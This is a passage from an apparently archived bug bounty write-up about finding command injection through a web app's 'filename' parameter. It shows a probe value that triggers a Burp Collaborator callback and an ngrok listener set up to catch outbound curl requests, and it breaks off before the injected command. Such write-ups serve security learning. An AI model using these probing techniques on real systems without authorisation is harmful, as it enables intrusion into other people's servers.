# When Life Throws Errors, I Throw Commands

- **Source URL:** https://medium.com/@iski/when-life-throws-errors-i-throw-commands-my-command-injection-bug-18969d979da4?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250311211810/https://medium.com/@iski/when-life-throws-errors-i-throw-commands-my-command-injection-bug-18969d979da4?source=rss------bug_bounty-5
- **Fetched:** 2026-12-15
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/9029 (id 9029)
- **Method:** trafilatura readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
Member-only story

Hey there..! 👋

Free [Link](https://web.archive.org/web/20250311211810/https://medium.com/@iski/when-life-throws-errors-i-throw-commands-my-command-injection-bug-18969d979da4?sk=a0a09ae439aea58e63fd99e5def3adcc)🎈

I wake up every day hoping to fix my life, but instead, I end up fixing someone else’s web app vulnerabilities. 😅

After a tragic attempt at making breakfast, how my boring day turned into a hacking rollercoaster! 🎢

# 🕵️ The Discovery: Filename or Commandline?

I was casually testing a web app when I stumbled upon a parameter named **filename**. Out of curiosity (and because I had nothing better to do), I entered this:

`filename=burp.com`
Guess what? I received an **SMTP request** from my Burp Collaborator server! 💥

At that moment, my brain went:

*“Hold on… is this thing vulnerable to Command Injection?!”*


Spoiler alert: It was.

- **“I can’t control my life, but I can control servers with** **curl**
**."**

# 🔑 The Exploitation: Curling My Way to Victory

I quickly spun up an **ngrok server** to catch outgoing requests:

`./ngrok http 80`
Then, I tried injecting a **curl command** into the vulnerable parameter:
